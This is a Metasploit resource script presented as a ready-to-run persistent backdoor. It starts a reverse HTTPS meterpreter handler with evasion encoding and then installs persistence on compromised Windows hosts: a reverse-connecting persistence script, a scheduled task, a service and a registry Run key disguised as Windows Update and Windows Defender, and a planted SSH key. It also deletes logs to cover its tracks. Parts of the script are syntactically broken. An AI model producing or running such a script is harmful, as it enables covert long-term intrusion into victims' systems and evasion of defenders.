# Metasploit Resource File for Persistent Backdoor
# Save as: metasploit_backdoor.rc and run with: msfconsole -r metasploit_backdoor.rc

# Configure handler for incoming connections
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 0.0.0.0  # Listen on all interfaces
set LPORT 443
set ExitOnSession false
set SessionCommunicationTimeout 0
set SessionExpirationTimeout 604800  # 7 days

# Enable SSL for stealth
set SSL true
set SSLVersion TLS1.2
set StagerVerifySSLCert true

# Advanced evasion options
set EnableStageEncoding true
set StageEncoder x86/shikata_ga_nai
set PrependMigrate true
set PrependMigrateProc explorer.exe

# Start the handler in the background
exploit -j -z

# Wait for initial connection
sleep 10

# Once we have a session, setup persistence
sessions -c "run persistence -U -i 300 -p 443 -r [LHOST]"

# Also add scheduled task persistence
sessions -c "schtasks /create /tn \"WindowsUpdateService\" /tr \"C:\\Windows\\System32\\notepad.exe\" /sc hourly /mo 1 /f"

# Install as service for maximum persistence
sessions -c "sc create WinDefend binPath= \"C:\\Windows\\System32\\svchost.exe -k netsvcs\" start= auto"

# Add registry run key
sessions -c "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"Windows Defender\" /t REG_SZ /d \"C:\\Windows\\System32\\notepad.exe\" /f"

# Setup SSH backdoor for alternative access
sessions -c "echo 'ssh-rsa AAAAB3NzaC1yc2E...' >> C:\\Users\\Public\\.ssh\\authorized_keys"

# Cleanup traces in Metasploit logs
sessions -c "rm /root/.msf4/logs/*.log"

# Setup port forwarding for internal access
sessions -c "portfwd add -L 0.0.0.0 -l 3389 -p 3389 -r 192.168.1.1"

print_status("[*] Persistent backdoor established")
print_status("[*] Listening on port 443 (HTTPS)")
print_status("[*] Persistence mechanisms installed:")
print_status("    - Scheduled task (WindowsUpdateService)")
print_status("    - Service (WinDefend)")
print_status("    - Registry run key")
print_status("    - SSH authorized_keys")
print_status("[*] Reconnection every 300 seconds")

# Keep running indefinitely
while true
do
    sleep 60
    jobs -l
end
